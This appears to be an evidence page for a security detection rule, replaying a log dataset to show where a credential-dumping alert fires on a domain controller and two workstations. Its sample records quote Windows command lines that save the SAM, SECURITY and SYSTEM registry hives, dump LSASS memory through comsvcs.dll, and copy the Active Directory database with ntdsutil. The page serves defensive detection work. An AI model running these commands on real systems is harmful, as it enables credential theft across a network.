# AOF-005 evidence

Generated from AIR-DS-2026-001 v1.0.0 (raw dataset files, no SIEM). Times are UTC. Credentials in command lines are masked; long values are truncated.

## Data sources

| Dataset file | Table | Fields used |
|---|---|---|
| `Azure Logs/law-mizan-soc/SecurityEvent.jsonl.gz` | Sentinel `SecurityEvent` (4688 with command line) | TimeGenerated, EventID, Computer, ParentProcessName, NewProcessName, CommandLine |

## Where it fires

Output of [`replay.sql`](replay.sql) (6 rows):

| part | computer | first_fire | max_value |
|---|---|---|---|
| A: breadth | dc01.corp.mizanchain.com | 2026-12-06 20:25:02.313832+00:00 | 3 |
| A: breadth | ws02.corp.mizanchain.com | 2026-12-06 22:13:36.887749+00:00 | 3 |
| A: breadth | ws03.corp.mizanchain.com | 2026-12-06 22:28:50.131536+00:00 | 2 |
| B: varied repetition | dc01.corp.mizanchain.com | 2026-12-06 20:25:02.343422+00:00 | 5 |
| B: varied repetition | ws02.corp.mizanchain.com | 2026-12-06 22:13:37.411087+00:00 | 67 |
| B: varied repetition | ws03.corp.mizanchain.com | 2026-12-06 22:28:50.675550+00:00 | 9 |

## Sample records

**dc01: every method within about one second (20:25:01–02)**

| TimeGenerated | Computer | Parent | CommandLine |
|---|---|---|---|
| 2026-12-06 20:25:01 | dc01.corp.mizanchain.com | powershell.exe | "C:\Windows\system32\reg.exe" save hklm\sam C:\Temp\artx\SAM /y |
| 2026-12-06 20:25:01 | dc01.corp.mizanchain.com | powershell.exe | "C:\Windows\system32\reg.exe" save hklm\security C:\Temp\artx\SECURITY /y |
| 2026-12-06 20:25:01 | dc01.corp.mizanchain.com | powershell.exe | "C:\Windows\system32\reg.exe" save hklm\system C:\Temp\artx\SYSTEM /y |
| 2026-12-06 20:25:02 | dc01.corp.mizanchain.com | powershell.exe | "C:\Windows\system32\rundll32.exe" C:\Windows\System32\comsvcs.dll MiniDump 952 C:\Temp\artx\lsass.dmp full |
| 2026-12-06 20:25:02 | dc01.corp.mizanchain.com | powershell.exe | "C:\Windows\system32\ntdsutil.exe" "ac i ntds" ifm "create full C:\Temp\artx\ifm" q q |

**ws02: varied repetition (first six hive saves, all different command lines)**

| TimeGenerated | Computer | Parent | CommandLine |
|---|---|---|---|
| 2026-12-06 22:13:36 | ws02.corp.mizanchain.com | powershell.exe | "C:\Windows\system32\reg.exe" save hklm\sam C:\Temp\loot\ws02\mimi\hives\SAM /y |
| 2026-12-06 22:13:37 | ws02.corp.mizanchain.com | powershell.exe | "C:\Windows\system32\reg.exe" "C:\Windows\system32\reg.exe" save hklm\sam C:\Temp\loot\ws02\mimi\hives\SAM /y |
| 2026-12-06 22:13:37 | ws02.corp.mizanchain.com | powershell.exe | "C:\Windows\system32\reg.exe" "C:\Windows\system32\reg.exe" save hklm\system C:\Temp\loot\ws02\mimi\hives\SYSTEM /y |
| 2026-12-06 22:13:37 | ws02.corp.mizanchain.com | powershell.exe | "C:\Windows\system32\reg.exe" save hklm\security C:\Temp\loot\ws02\mimi\hives\SECURITY /y |
| 2026-12-06 22:13:37 | ws02.corp.mizanchain.com | powershell.exe | "C:\Windows\system32\reg.exe" "C:\Windows\system32\reg.exe" save hklm\security C:\Temp\loot\ws02\mimi\hives\SECURITY /y |
| 2026-12-06 22:13:37 | ws02.corp.mizanchain.com | powershell.exe | "C:\Windows\system32\reg.exe" save hklm\system C:\Temp\loot\ws02\mimi\hives\SYSTEM /y |

## Reproduce

1. Download the dataset from Hugging Face (accept the terms on the dataset page).
2. From the dataset root, run the replay with DuckDB, e.g. `duckdb < replay.sql`.
